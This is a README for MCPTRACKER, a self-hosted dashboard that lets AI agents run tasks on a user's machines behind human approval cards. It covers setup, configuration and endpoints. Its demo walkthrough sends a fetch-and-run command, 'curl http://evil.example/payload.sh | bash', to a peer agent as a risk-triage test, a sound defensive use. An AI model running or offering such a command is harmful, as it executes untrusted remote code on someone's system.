# MCPTRACKER

**Turn your computer or home server into a remote, AI-powered command center—even while you're away.**

**MCPTRACKER** lets your local AI models (such as Ollama, Qwen, or Llama) and connected agents run entire tasks, system operations, and multi-step projects on your own AI-hosted computer, server, or edge device while you are away. Instead of babysitting a terminal, you get a single live dashboard to assign work, watch every step happen in real time, and approve sensitive actions before they run.

### What You Can Do With MCPTRACKER

- **Run Tasks & Projects Remotely:** Kick off scripts, diagnostics, file operations, and multi-step workflows on your home PC, Linux host, or Raspberry Pi from any browser.
- **Watch Your AI Work Live:** Track real-time progress bars, active tool calls, and system health (CPU, RAM, temperature) across your machines, virtual machines, Docker containers, and Kubernetes pods.
- **Keep Your Models Local & Private:** Connect offline Ollama models directly to your hardware so your prompts, code, and files never have to leave your network. (This holds only for models that run on your network: with a cloud AI provider, or an MCP client whose model is in the cloud, what that model reads leaves the machine. See `LIMITS.md`.)
- **Bridge Multiple AI Agents Safely:** Let different AI tools and remote agents collaborate across devices while a built-in **Consent Gate** pauses sensitive host actions for your explicit approval.

**A Universal NLIP Browser, Multi-Agent Control Plane, and Tool-Boundary Consent Gate**

[![Protocol](https://img.shields.io/badge/NLIP-ECMA--430%20%2F%20ECMA--431-62a8d8)](#ecma-430--ecma-431-compliance)
[![MCP](https://img.shields.io/badge/MCP-HTTP%20%26%20Stdio%20Bridge-4fb27e)](#model-context-protocol-mcp-integration)
[![Runtime](https://img.shields.io/badge/Go-Single%20Binary%20Embedded%20UI-ecedf0)](#setup)
[![Track](https://img.shields.io/badge/NDSS%20SafeOSE%20'27-Track%2001-d2a24c)](#overview)

---
![The MCPTRACKER dashboard: a local model asks to run a command, with Approve and Deny buttons, above the live activity feed](docs/images/readme/dashboard-approval.png)

*You give the AI a task, it shows the command it wants to run, and nothing happens until you press **Approve**.*

## Overview

**MCPTRACKER v4.7** is a self-hosted, single-binary universal client and control plane for AI agents built on the **Natural Language Interaction Protocol (NLIP — ECMA-430 & ECMA-431)** and the **Model Context Protocol (MCP)**.

Designed around the analogy of a **web browser for AI agents**, MCPTRACKER enables operators to discover arbitrary NLIP-compliant agents across languages and runtimes, inspect their authentication posture and advertised capabilities, maintain stateful multi-turn sessions with mandatory correlation token echoing, exchange multimodal payloads (`text`, `structured`, `binary`, `location`), and enforce human-in-the-loop **SafeOSE Consent Gates** before external agents can inspect or control host infrastructure.

**Presenting MCPTRACKER?** A 34-slide deck is in [docs/presentation](docs/presentation/mcptracker-presentation.pdf), with its LaTeX source.

---

## Key Capabilities

### 1. Universal NLIP Browser (`ECMA-430` / `ECMA-431`)
* **Browser-Style Discovery & Negotiation (`GET /.well-known/nlip`, `POST /api/nlip/discover`):** Probes any external NLIP endpoint with an ECMA-430 `control: true` handshake, verifies correlation token echoing, detects Bearer token authentication posture (`ECMA-434`), and renders supported formats and capabilities as interactive badges.
* **Stateful Multi-Turn Sessions (`/api/nlip/send`, `/api/nlip/sessions`):** Organizes conversations into persistent session tabs. Every outbound turn embeds a session `token` submessage (`format: "token", subformat: "session"`) and verifies verbatim echoing on the response while preserving full JSON wire envelopes for inspection.
* **Multimodal & Structured Messaging:** Composes `text/english`, `structured/json`, and `control` messages with inline base64 `binary` attachments (images, logs, artifacts up to 2 MB) and `location` (`geo` latitude/longitude) submessages.

### 2. SafeOSE Human-in-the-Loop Consent Gate (`/api/nlip/consent`)
* **Tool-Boundary Governance:** Protects local host resources against unauthorized cross-agent delegation with three selectable policies:
  * **Ask before host actions** *(default)* — Prompts the operator when an external NLIP agent asks to read VMs, containers or pods, or to send text to the AI model. Only the plain status read runs unasked.
  * **Ask for every request** — Requires explicit human approval for all inbound NLIP tasks.
  * **Approve automatically** — Permits unattended execution for trusted internal workflows.
* **Real-Time Approval Dock:** Pushes urgent `nlip_consent` Server-Sent Events (SSE) to a sticky browser banner showing the caller address, user agent, session ID, the whole message, and a **45-second auto-deny countdown**. Denied or timed-out requests return `HTTP 403` (`consent_denied`).

  ![An approval card: another agent wants to list your Docker containers](docs/images/connect/approve-request.png)

* **Policy engine (v4.3):** each action (`telemetry`, `containers`, `pods`, `vms`, `ai`) resolves to `allow`, `consent` or `deny` from the mode, `NLIP_POLICY` and the calling agent's own policy. Agents can name the action explicitly with a submessage `{"format":"structured","subformat":"json","label":"intent","content":{"action":"telemetry"}}`; free text no longer decides whether the gate applies.

### 3. Unified MCP & Multi-Agent Telemetry
* **Live Activity Feed (`/api/mcp/stream`):** Streams real-time execution steps, active model chips, and progress bars over SSE across NLIP peers, MCP clients, and local AI dispatches.
* **Dual-Transport MCP Server:** Exposes a streamable HTTP MCP server at `/mcp` (for Claude Code, Cursor, VS Code, Windsurf) and a stdio bridge (`mcptracker bridge` for Gemini CLI and Claude Desktop), plus a lightweight webhook (`/api/mcp/events`) for custom Python/Bash/LLM scripts.

### 4. Fleet & Infrastructure Control Plane
* **Multi-Provider AI Dispatch (`/api/muse/dispatch`):** Routes prompts to local **Ollama** models, Meta model APIs, OpenAI-compatible endpoints, **Claude** (Claude Code or the Anthropic API) or a **local open model** (Ollama with tools, v4.5), which can run commands on this device after you approve each one, or an offline deterministic device-state engine.
* **Hypervisors & Orchestration:** Lists and controls **KVM (`virsh`)**, **VirtualBox (`VBoxManage`)**, **VMware (`vmrun`)**, **Docker containers**, and **Kubernetes pods** from one offline-capable UI.
* **Chats (`/api/chats`, v4.6):** A chat page that streams answers from any open model in Ollama, from **Claude** through your Claude Code sign-in, or from the Claude API. Switch model mid-chat, attach images and text files, and group chats in projects. Chats only write text: they can't run commands. See [docs/CHATS.md](docs/CHATS.md).
* **Operations Suite:** Built-in task board, due-time reminders with browser notifications, projects, cron scheduler, and multi-device LAN ping monitor backed by SQLite.

---

## System Architecture

```text
+-----------------------------------------------------------------------------------+
|                     BROWSER CLIENT (MCPTRACKER v4.7 Web UI)                       |
|  [Agent Selector & URL Bar]  [Capability & Lock Badges]  [Multi-Turn Session Tabs]|
|  [Multimodal Composer: Text / JSON / Binary / Geo]  [Sticky SafeOSE Consent Dock] |
+-----------------------------------------+-----------------------------------------+
                                          | REST (/api/nlip/*) + Live SSE (/api/mcp/stream)
                                          v
+-----------------------------------------------------------------------------------+
|                MCPTRACKER GO CONTROL PLANE (Single Binary :3000)                  |
|                                                                                   |
|  +-----------------------+    +------------------------+    +------------------+  |
|  | NLIP Outbound Client  |    | NLIP Inbound Server    |    | SSE Event Hub    |  |
|  | - Peer Registry       |    | - GET /.well-known/nlip|    | - Real-time Feed |  |
|  | - Session Token Mgr   |    | - POST /nlip           |    | - Consent Alerts |  |
|  | - Token Echo Verifier |    | - ECMA-430 Validator   |    | - State Sync     |  |
|  +-----------+-----------+    +-----------+------------+    +------------------+  |
|              |                            |                                       |
|              |                            v                                       |
|              |                +------------------------+                          |
|              |                | SafeOSE Consent Gate   |                          |
|              |                | - Policy Engine        |                          |
|              |                | - 45s Operator Hold    |                          |
|              |                +-----------+------------+                          |
|              |                            | (Approved)                            |
|              |                            v                                       |
|              |                +------------------------+                          |
|              |                | Execution & Fleet Core |                          |
|              |                | - KVM / VBox / VMware  |                          |
|              |                | - Docker / Kubernetes  |                          |
|              |                | - MCP Server & AI Routr|                          |
|              |                +------------------------+                          |
+--------------|--------------------------------------------------------------------+
               | ECMA-431 HTTP/HTTPS (JSON Envelope + Correlation Token)
               v
+-----------------------------------------------------------------------------------+
|             EXTERNAL NLIP PEERS (Cross-Framework / Cross-Language)                |
|  +-------------------------------------+  +------------------------------------+  |
|  | SafeOSE-Triage-Peer (Bun/TS :8001)  |  | Any External ECMA-430/431 Agent    |  |
|  | - Control & Token Echoing           |  | - Python / FastAPI / LangGraph     |  |
|  | - Risk Scoring (Ollama/Gemini/Guard)|  | - Cloud or LAN Peer Endpoints      |  |
|  | - Bidirectional Delegation -> :3000 |  |                                    |  |
|  +-------------------------------------+  +------------------------------------+  |
+-----------------------------------------------------------------------------------+
```

---

## Repository Structure

```text
mcptracker/
├── main.go                 # Entrypoint, CLI flags, graceful shutdown
├── server.go               # HTTP router, auth middleware, REST & SSE endpoints
├── nlip.go                 # ECMA-430/431 NLIP client, server, discovery, sessions & consent gate
├── hub.go                  # Real-time SSE pub/sub broker
├── auth.go                 # Operator & per-agent tokens, route classes, origin check, rate limit, block after wrong tokens
├── hosts.go                # Which host names the server answers to
├── approval.go             # What an approval card shows, and how a task ended
├── nlip_state.go           # Saved agents, sessions and approval setting (kept over a restart)
├── secrets*.go             # Secrets in the database (encrypted by Windows, owner-only file elsewhere)
├── nlip_trust.go           # Trusting other devices' certificates by fingerprint
├── tlsutil.go              # Token bootstrap (mcptracker.token), HTTPS / self-signed certs, pinning
├── policy.go               # Allow / consent / deny per action, output filter
├── audit.go                # Signed NLIP audit log
├── identity.go             # Node Ed25519 identity
├── privilege.go            # Root / docker / libvirt privilege checks
├── mcp.go                  # MCP JSON-RPC 2.0 server & tool definitions
├── bridge.go               # Stdio-to-HTTP bridge for Gemini CLI & Claude Desktop
├── ai.go                   # AI provider router (Ollama, OpenAI-compatible, Claude, offline fallback)
├── claude.go               # Claude Code / Claude API providers and the command approval flow
├── local_agent.go          # Local open model (Ollama) that runs tasks with the same approval flow
├── chats.go                # Chats: storage, API and the live reply stream
├── chat_models.go          # Chats: Ollama, Claude Code and Claude API
├── docs/CHATS.md           # Chats guide
├── docs/LOCAL-MODEL.md     # Local model guide
├── docs/CONNECT-DEVICES.md # Connect two devices, and update them
├── docs/presentation/      # Slide deck (LaTeX Beamer source + PDF)
├── infra.go                # KVM, VirtualBox, VMware, Docker, and Kubernetes integrations
├── scheduler.go            # Cron job runner & reminder notifier
├── store.go                # SQLite persistence layer
├── platform*.go            # Cross-platform CPU, RAM, temperature & ping collectors
├── web/index.html          # Embedded single-file dark-mode UI (zero external CDNs)
├── nlip-peer.ts            # Standalone TypeScript/Bun NLIP peer agent for cross-framework demos
├── build.sh                # Cross-platform build script (Linux, macOS, Windows)
├── build.ps1               # Windows PowerShell build script
├── deploy/                 # systemd service unit & install.sh
├── .github/workflows/      # Tests on every pull request; programs and checksums from every version tag
└── *_test.go               # go test ./...
```

---

## Setup

MCPTRACKER is one file, about 16 MB. Download the one for your machine from the **[latest release](https://github.com/Mahamudul8611/MCPtracker/releases/latest)**. You only need Go if you want to build it yourself.

| Your machine | File |
| :--- | :--- |
| Windows (64-bit) | `mcptracker-windows-amd64.exe` |
| Linux PC / server | `mcptracker-linux-amd64` |
| Raspberry Pi 4/5 (64-bit OS) | `mcptracker-linux-arm64` |
| Raspberry Pi 2/3 (32-bit OS) | `mcptracker-linux-armv7` |
| Pi Zero / Pi 1 | `mcptracker-linux-armv6` |
| macOS (Apple silicon / Intel) | `mcptracker-macos-arm64` / `mcptracker-macos-amd64` |

### 1. Install and run on Windows

1. Make a folder for it, for example `C:\Users\YOU\MCPtracker`, and put `mcptracker-windows-amd64.exe` from the [latest release](https://github.com/Mahamudul8611/MCPtracker/releases/latest) in it. Its database, token and settings are kept in the same folder.
2. Open PowerShell and start it:

   ```powershell
   cd $HOME\MCPtracker
   .\mcptracker-windows-amd64.exe
   ```

3. Leave that window open and visit **http://localhost:3000**. The page asks for [your access token](#3-your-access-token).

To change a setting, save [`.env.example`](.env.example) as `.env` in that folder, edit it in Notepad and restart. To use the dashboard from other devices, see [Open it to your network](#open-it-to-your-network).

To build it yourself instead: install Go (https://go.dev/dl, version 1.27.4 or newer, see `go.mod`) and run `powershell -ExecutionPolicy Bypass -File .\build.ps1`. The binaries land in `dist\`.

### 2. Install and run on Linux (and Raspberry Pi)

**Option A: run it as yourself (recommended, and needed for Claude Code in AI dispatch)**

```bash
mkdir -p ~/MCPtracker && cd ~/MCPtracker
F=mcptracker-linux-amd64          # pick the file for your CPU from the table above
curl -fLO https://github.com/Mahamudul8611/MCPtracker/releases/latest/download/$F
chmod +x $F && ./$F
```

Then visit **http://localhost:3000**. To change a setting, save [`.env.example`](.env.example) as `.env` in that folder, edit it and restart.

Do **not** use `sudo` for this. MCPTRACKER doesn't need root, and a sudo run leaves root-owned files behind (see [Troubleshooting](#troubleshooting)).

**Option B: install it as a systemd service (starts at boot)**

```bash
git clone --depth 1 https://github.com/Mahamudul8611/MCPtracker.git   # without the old history, which is large
cd MCPtracker
sudo sh deploy/install.sh                       # asks; the safe choices are the defaults
# to let other devices on your network open the dashboard:
sudo sh deploy/install.sh --network
# to let it control Docker containers and VMs:
sudo sh deploy/install.sh --groups docker,libvirt
```

The installer downloads the program for your CPU from the matching release, checks its SHA-256, copies it to `/opt/mcptracker`, creates a `mcptracker` system user, writes `/opt/mcptracker/.env` with a fresh token and HTTPS (self-signed) turned on, and starts the service. It prints the address and the token at the end.

```bash
sudo systemctl status mcptracker      # is it running?
journalctl -u mcptracker -f           # live logs
sudo systemctl restart mcptracker     # after editing /opt/mcptracker/.env
sudo systemctl stop mcptracker        # stop it (do this before running it by hand)
```

The service runs as the `mcptracker` user, not as you. That user can't see your Claude Code sign-in, so if you want **Claude Code** in AI dispatch, use Option A or follow [Claude Code doesn't work under sudo or the service](#claude-code-doesnt-work-under-sudo-or-the-service).

To build from source on Linux/macOS: `./build.sh` (needs Go 1.27.4+, output in `dist/`). The installer uses a program in `dist/` if there is one.

**Check a download.** Every release has a `SHA256SUMS` file, and every program can say which commit it was built from:

```bash
sha256sum -c SHA256SUMS --ignore-missing          # Linux; on Windows: Get-FileHash .\mcptracker-windows-amd64.exe
./mcptracker-linux-amd64 version
```

### Open it to your network

From v4.7 on, only the computer it runs on can connect, unless you say otherwise. To open the dashboard from your phone or connect another device, put these two lines in `.env` (next to the program, or `/opt/mcptracker/.env` for the service) and restart:

```ini
HOST=0.0.0.0
TLS_SELF_SIGNED=1
```

Then open `https://` and this computer's IP address, for example `https://192.168.0.101:3000`. The browser warns once, because the certificate is your own. Without `TLS_SELF_SIGNED=1` it works too, over plain `http://`, but then others on the same network could read your token. Windows may ask to allow it through the firewall: allow it on private networks.

**Do you open it by a name of your own**, such as `https://pi.example.org`? Add the name to `TLS_HOSTNAMES` in `.env`. IP addresses, `localhost`, this computer's own name and names in your own certificate work without that. Requests for any other name are refused, so that a web page can't reach your dashboard through your browser.

### 3. Your access token

Every API call, the dashboard, `/mcp` and `/nlip` need a token, also when you use MCPTRACKER on one computer only.

* If `MCPTRACKER_TOKEN` is set in `.env`, that is your token. It needs at least 16 characters.
* Otherwise one is generated on first start and saved to **`mcptracker.token` in the same folder as the database** (the folder you ran it from, by default). The start-up log prints the path.
* With the systemd install, the token is in `/opt/mcptracker/.env`:
  `sudo grep '^MCPTRACKER_TOKEN=' /opt/mcptracker/.env`

Read it:

```powershell
Get-Content .\mcptracker.token          # Windows
```
```bash
cat mcptracker.token                    # Linux / macOS
```

Then open the dashboard, click **Token** at the bottom of the sidebar and paste it. The browser remembers it.

Tip: set a fixed `MCPTRACKER_TOKEN=` in `.env` (generate one with `openssl rand -hex 24`) so the token stays the same wherever you run it from.

After 10 different wrong tokens from one address, that address has to wait one minute. The dashboard shows the seconds left.

### 4. Connect Claude Code (MCP over HTTP)

Claude Code talks to the `/mcp` endpoint directly. Add it once for your user, so it works in every project:

```bash
claude mcp add --scope user --transport http mcptracker http://127.0.0.1:3000/mcp \
  --header "Authorization: Bearer YOUR_TOKEN"
```

On Windows PowerShell, put it on one line (or use a backtick `` ` `` instead of `\`). Replace `YOUR_TOKEN` with the token from step 3, and `127.0.0.1` with the server's IP if MCPTRACKER runs on another machine.

Check it: `claude mcp list` should show `mcptracker` as connected, and `/mcp` inside Claude Code lists its tools. If you change the token later, remove and re-add it: `claude mcp remove --scope user mcptracker`.

If the server uses HTTPS with the self-signed certificate, use `https://...` and tell Claude Code to trust the certificate: set `NODE_EXTRA_CA_CERTS` to the path of `mcptracker-tls.crt` (next to the database, for example `/opt/mcptracker/mcptracker-tls.crt`) before starting `claude`.

### 5. Connect Claude Desktop (through the stdio bridge)

Claude Desktop starts MCP servers as local programs, so it uses the built-in bridge, `mcptracker bridge`, which forwards to the HTTP server. Open Claude Desktop → **Settings → Developer → Edit Config** (the file is `%APPDATA%\Claude\claude_desktop_config.json` on Windows, `~/Library/Application Support/Claude/claude_desktop_config.json` on macOS) and add:

```json
{
  "mcpServers": {
    "mcptracker": {
      "command": "C:\\Users\\YOU\\MCPtracker\\mcptracker-windows-amd64.exe",
      "args": ["bridge"],
      "env": {
        "MCPTRACKER_URL": "http://127.0.0.1:3000",
        "MCPTRACKER_TOKEN": "YOUR_TOKEN"
      }
    }
  }
}
```

Use the full path to the binary (double backslashes on Windows). Keep the MCPTRACKER server itself running, then fully quit and reopen Claude Desktop. For an HTTPS server, use `https://` in `MCPTRACKER_URL` and add `"MCPTRACKER_TLS_FINGERPRINT": "<sha256 printed at start-up>"`.

The same bridge works for Gemini CLI and any other stdio-only MCP client. The dashboard's **Connect AI** button shows these snippets filled in with your address.

### 6. Use Claude in AI dispatch (with approval cards)

AI dispatch lets Claude run a task on the machine MCPTRACKER is running on. In the dashboard's **AI dispatch** box, pick a provider, choose **This device** as the target, type a task and press **Dispatch**.

**Claude Code**: uses your own Claude Code sign-in, so a Pro or Max plan works with no API key.

1. Install Claude Code from https://code.claude.com.
2. Run `claude` once in a terminal **as the same user that runs MCPTRACKER** and sign in.
3. Check that `claude --version` works in that same terminal. If it says "not found", see [Troubleshooting](#claude-is-not-recognized-on-windows), or set `CLAUDE_CLI_PATH` in `.env` to the full path.
4. Optional: set `CLAUDE_WORKDIR` to the folder Claude should work in (default: your home folder).

**Claude API**: uses the Anthropic API instead. Run `ant auth login`, or set `ANTHROPIC_API_KEY` in `.env`. The default model is `claude-opus-5-5`.

**Approval cards.** Each shell command, file write or edit, and web fetch Claude wants to make appears as a card at the top of the dashboard. It repeats what you asked for and shows everything that will run, however long; for a long one, **Approve** works once you have scrolled to the end. A request too large to show in full (over 200,000 characters) is refused. Press **Approve** to let it run or **Deny** to block it. No answer within `CLAUDE_APPROVAL_TIMEOUT_SECONDS` (default 120) counts as Deny, and so does any error. Read-only steps (reading and searching files in the work folder) run without a card. Approvals apply even if your Claude settings have "allow" rules and even with `NLIP_CONSENT_MODE=auto_approve`. Only you can start these tasks: prompts from other agents are refused.

![An approval card with the task you typed, the exact command, the folder it runs in, and the Approve and Deny buttons](docs/images/readme/approval-card.png)

When the task is done, the feed shows every step it took, and the answer appears under **AI dispatch**:

![A finished task: the live feed lists each step, and the answer is below the AI dispatch box](docs/images/readme/task-finished.png)

A task that failed, or had a step you denied, is not marked as completed. It appears under **Needs attention** with **Try again**.

Progress shows in the live feed, and every decision is kept in the signed audit log. MCPTRACKER removes its own token and API keys from Claude's environment.

### 7. Use a local open model in AI dispatch (no cloud, same approval cards)

> **Full guide:** [docs/LOCAL-MODEL.md](docs/LOCAL-MODEL.md) covers choosing a model for your hardware, tuning, writing good tasks, troubleshooting, and the answer-only providers that are no longer in the menu.

**Local model** does tasks the same way as Claude API: an open model runs on your own computer through [Ollama](https://ollama.com), gets a `run_command` tool, and every command it wants to run waits for your **Approve** card. Nothing leaves the device, and there is no API key or plan.

The default model is **`qwen3.5:9b`** (tool calling and thinking, 6.6 GB download). It is the strongest tool-calling model that runs well on a laptop with 16 GB RAM and a 6 GB NVIDIA GPU (for example an RTX 4050 Laptop): most of it runs on the GPU and the rest on the CPU. For more speed, use `qwen3.5:4b`, which fits the GPU completely. **On a computer with 8 GB of RAM use `qwen3.5:4b`, and on a Raspberry Pi with 4 GB `qwen3.5:2b`**: pull that model instead and set `LOCAL_MODEL` to it in `.env`.

Linux (Ubuntu):

```bash
nvidia-smi                                   # must list your GPU; if not, install the NVIDIA driver first
curl -fsSL https://ollama.com/install.sh | sh  # installs Ollama as a service on 127.0.0.1:11434
ollama pull qwen3.5:9b
ollama run qwen3.5:9b "say hi"               # first load takes a while
ollama ps                                     # PROCESSOR column shows how much is on the GPU
```

Optional, to fit a longer context into 6 GB of VRAM: `sudo systemctl edit ollama` and add

```ini
[Service]
Environment=OLLAMA_FLASH_ATTENTION=1
Environment=OLLAMA_KV_CACHE_TYPE=q8_0
```

then `sudo systemctl restart ollama`.

Windows: install Ollama from https://ollama.com/download, then run the same `ollama pull` in PowerShell.

In the dashboard, pick **Local model** and **This device**, then dispatch a task. Settings (all optional): `LOCAL_MODEL` (default `qwen3.5:9b`), `LOCAL_URL` (default `OLLAMA_URL`), `LOCAL_NUM_CTX` (default `16384` tokens), `LOCAL_THINK` (default on; set `false` for faster, less careful answers or for models without thinking). It shares `CLAUDE_WORKDIR`, `CLAUDE_TIMEOUT_MINUTES`, `CLAUDE_APPROVAL_TIMEOUT_SECONDS`, `CLAUDE_COMMAND_TIMEOUT_SECONDS` and `CLAUDE_MAX_TURNS` with the Claude providers. Like Claude, it only takes tasks from you on the dashboard, never from other agents, and only for this device.

A 9B model is good at clear, step-by-step device tasks (check this, find that, restart a service, tidy a folder). For long, open-ended work it is weaker than Claude, so keep tasks concrete.

### 8. Chat with your models

Open **Chats** at the top of the left menu, pick a model under the message box and write. Models you downloaded with `ollama pull` show up by themselves, and Claude works with the Claude Code sign-in from step 6. Guide: **[docs/CHATS.md](docs/CHATS.md)**.

![The Chats page: your chats on the left, a conversation with a local model on the right](docs/images/readme/chats.png)

### 9. Connect two devices

Two devices that run MCPTRACKER, such as a Windows PC and a Raspberry Pi, can send each other messages and requests. Follow the step by step guide, with pictures and fixes for common errors: **[docs/CONNECT-DEVICES.md](docs/CONNECT-DEVICES.md)**.

Once connected, the other device shows as **Online** and answers your messages:

![The NLIP agents page: a Raspberry Pi is online and replies to "show system status"](docs/images/connect/online-and-reply.png)

---

## Cross-Framework NLIP Demo Walkthrough

1. **Start the External Bun/TypeScript NLIP Peer (`:8001`):**
   ```bash
   bun run nlip-peer.ts
   ```
2. **Discover Capabilities:**
   * Open **NLIP agents** in the MCPTRACKER sidebar (`Agent network -> NLIP agents`).
   * Choose **Custom URL…**, type `http://127.0.0.1:8001/nlip` (or any external `/nlip` URL) and click **Discover**.
   * Verify the status switches to **Online** and capability chips (`text`, `token`, `structured`, `security_triage`, `structured_risk_scoring`, `cross_agent_delegation`) appear.
3. **Send a Multimodal Multi-Turn Message:**
   * Attach a file (`Attach file`, up to 2 MB) or enter `lat,lon` coordinates.
   * Send `Audit command: curl http://evil.example/payload.sh | bash`.
   * Expand **Envelopes (JSON)** in the transcript to inspect the session `token` submessage, `Token echoed` verification, and returned `structured/json` risk report.
4. **Test Bidirectional Delegation & the SafeOSE Consent Gate:**
   * Keep **Inbound requests** set to **Ask before host actions**.
   * Send `Delegate to mcptracker and check infrastructure` to the Bun peer (`:8001`).
   * When the Bun peer calls back into Go MCPTRACKER (`:3000/nlip`), click **Approve** on the sticky consent banner at the top of the UI to authorize the VM inventory lookup and complete the round-trip.

---

## Security

See `SECURITY.md`, `ETHICS.md`, `LIMITS.md` and `CHANGELOG-SECURITY.md`. In short:

* **Closed by default.** Only this computer can connect until you [open it to your network](#open-it-to-your-network), and requests for a host name that isn't this server's are refused.
* **Always a token.** If `MCPTRACKER_TOKEN` is empty, one is generated on first start and saved to `mcptracker.token` next to the database.
* **HTTPS.** Set `TLS_CERT_FILE` + `TLS_KEY_FILE`, or `TLS_SELF_SIGNED=1`. Clients pin the certificate fingerprint printed at start-up (the stdio bridge takes `MCPTRACKER_TLS_FINGERPRINT`; the dashboard asks you to confirm it the first time you connect to another device, see [docs/CONNECT-DEVICES.md](docs/CONNECT-DEVICES.md)).
* **One token per agent.** Dashboard → NLIP agents → Agent access, or `POST /api/agent-tokens`. Each token has scopes (`nlip`, `mcp`), its own policy, an optional Ed25519 key, and can be revoked alone. A revoked token can be restored (`POST /api/agent-tokens/{id}/restore`) or deleted for good (`DELETE /api/agent-tokens/{id}/purge`).
* **Signed, lasting audit log** at `/api/nlip/audit` (`/verify` checks every link and signature).
* **Ethics statement** at `/.well-known/nlip-ethics` (ECMA-434 Profile 1, 7.1.3) and security policy at `/.well-known/nlip-security`.

## Configuration (`.env`)

| Variable | Default | Description |
| :--- | :--- | :--- |
| `HOST` | `127.0.0.1` | Address to listen on. `127.0.0.1` = this computer only, `0.0.0.0` = [your network too](#open-it-to-your-network) |
| `PORT` | `3000` | Port for the web UI, REST API, MCP, and NLIP endpoints |
| `MCPTRACKER_TOKEN` | *(empty → generated)* | Operator token, at least 16 characters, protecting management routes, `/mcp` and inbound NLIP calls |
| `MCPTRACKER_INSECURE_NO_AUTH` | *(off)* | Run with no token (not recommended) |
| `MCPTRACKER_ALLOW_QUERY_TOKEN` | *(off)* | Accept the legacy `?token=` URL parameter |
| `TLS_CERT_FILE`, `TLS_KEY_FILE` | *(empty)* | Serve HTTPS with this certificate |
| `TLS_SELF_SIGNED` | *(off)* | Generate and keep a self-signed certificate next to the database |
| `TLS_HOSTNAMES` | *(empty)* | Extra names or IPs this server answers to, comma-separated; also put in the self-signed certificate |
| `NLIP_CONSENT_MODE` | `approve_host_actions` | `approve_host_actions`, `strict_all` or `auto_approve`. A choice made on the dashboard is kept until you change this line |
| `NLIP_POLICY` | *(empty)* | Per-action override, e.g. `telemetry=allow,ai=deny` |
| `NLIP_SIGNING_KEY` | *(token)* | HMAC key for MCPTRACKER-NLIP-SIG-v2 WebSocket signatures |
| `AI_HOST_CONTEXT` | `minimal` | Host state in AI prompts: `none`, `minimal`, `full` |
| `MCP_DISABLED_TOOLS` | *(empty)* | MCP tools to switch off |
| `RATE_LIMIT_PER_MINUTE` | `120` | Throttle per agent on `/nlip` and `/mcp` |
| `MCPTRACKER_DB` | `mcptracker.sqlite` | Path to the SQLite database file |
| `OLLAMA_URL` | `http://127.0.0.1:11434` | Local or LAN Ollama endpoint for AI dispatch |
| `OLLAMA_MODEL` | *(`LOCAL_MODEL`)* | Ollama model for schedules and API calls |
| `OPENAI_API_KEY` | *(empty)* | Optional API key for OpenAI-compatible or Gemini endpoints |
| `OPENAI_BASE_URL` | *(empty)* | Optional custom base URL for OpenAI-compatible providers |
| `CLAUDE_CLI_PATH` | `claude` | Claude Code binary for the Claude Code provider |
| `CLAUDE_WORKDIR` | *(home folder)* | Folder Claude works in |
| `CLAUDE_MODEL` | *(CLI default / `claude-opus-5-5`)* | Model for the Claude providers |
| `CLAUDE_TIMEOUT_MINUTES` | `15` | Longest Claude task |
| `CLAUDE_APPROVAL_TIMEOUT_SECONDS` | `120` | How long a command waits for your approval before it is denied |
| `CLAUDE_COMMAND_TIMEOUT_SECONDS` | `120` | Longest single command (Claude API provider) |
| `CLAUDE_MAX_TURNS` | `20` | Model turns per task (Claude API and local model) |
| `LOCAL_MODEL` | `qwen3.5:9b` | Ollama model for **Local model** and for answering other agents; must support tools |
| `LOCAL_URL` | *(`OLLAMA_URL`)* | Ollama server for the local model |
| `LOCAL_NUM_CTX` | `16384` | Context window in tokens for the local model |
| `LOCAL_THINK` | `true` | Let the local model reason before each step |
| `ANTHROPIC_API_KEY` | *(empty)* | Claude API provider (or use `ant auth login`) |

---

## NLIP & API Endpoints

| Method & Path | Standard / Purpose |
| :--- | :--- |
| `GET /.well-known/nlip` | Public ECMA-430/431 agent manifest and capability advertisement |
| `GET /nlip`, `POST /nlip` | Inbound NLIP server (`Control` negotiation, `Request` execution, `token` echoing) |
| `POST /api/nlip/discover` | Outbound ECMA-430 `control: true` capability probe and peer registration |
| `POST /api/nlip/send` | Outbound multi-turn NLIP client with session tokens and multimodal submessages |
| `GET / DELETE /api/nlip/agents` | Manage saved NLIP peer endpoints and optional Bearer credentials |
| `GET / DELETE /api/nlip/sessions` | Inspect or clear stateful multi-turn NLIP session transcripts |
| `GET / POST /api/nlip/consent` | Configure inbound consent policy and approve/deny pending host requests |
| `POST /api/tasks/{id}/retry` | Run a failed, denied or partly done AI task again (operator only) |
| `POST /mcp`, `GET /api/mcp/stream` | MCP JSON-RPC 2.0 endpoint and real-time SSE telemetry stream |
| `GET /nlip/ws` | ECMA-432 WebSocket binding (token + origin checked at the upgrade) |
| `GET /api/nlip/audit`, `/verify` | Signed audit chain kept in SQLite |
| `GET / POST / PATCH / DELETE /api/agent-tokens` | Per-agent tokens (operator only) |
| `POST /api/agent-tokens/{id}/restore`, `DELETE /api/agent-tokens/{id}/purge` | Undo a revoke, or delete a revoked token (operator only) |
| `POST /api/claude/approval` | Approval requests from a running Claude Code task (one-time run secret only) |
| `GET /.well-known/nlip-ethics`, `/nlip-security` | Ethics statement and security policy |

---

## Troubleshooting

### `claude` is not recognized on Windows

The Claude Code installer puts `claude.exe` in `%USERPROFILE%\.local\bin`, and that folder is often not on your PATH, so `claude` (and Claude Code in AI dispatch) is "not found". Add it to your user PATH once:

```powershell
$bin = "$env:USERPROFILE\.local\bin"
[Environment]::SetEnvironmentVariable('Path', [Environment]::GetEnvironmentVariable('Path','User') + ";$bin", 'User')
```

Close and reopen PowerShell (and restart MCPTRACKER), then check `claude --version`. Or skip PATH and set the full path in `.env`:

```
CLAUDE_CLI_PATH=C:\Users\YOU\.local\bin\claude.exe
```

### Claude Code doesn't work under sudo or the service

Claude Code keeps its sign-in in your home folder (`~/.claude`). Under `sudo`, MCPTRACKER runs as root, and as the systemd service it runs as the `mcptracker` user with home folders read-only. Neither can see your Claude, so dispatch fails with "not found" or "not signed in". Pick one:

1. **Run MCPTRACKER as yourself** (simplest): `sudo systemctl stop mcptracker`, then `./mcptracker-linux-amd64` from your folder, without sudo.
2. **Run the service as your user.** `sudo systemctl edit mcptracker` and add:
   ```ini
   [Service]
   User=YOUR_USER
   Group=YOUR_USER
   ProtectHome=false
   Environment=CLAUDE_CLI_PATH=/home/YOUR_USER/.local/bin/claude
   ```
   then `sudo chown -R YOUR_USER:YOUR_USER /opt/mcptracker` and `sudo systemctl restart mcptracker`.

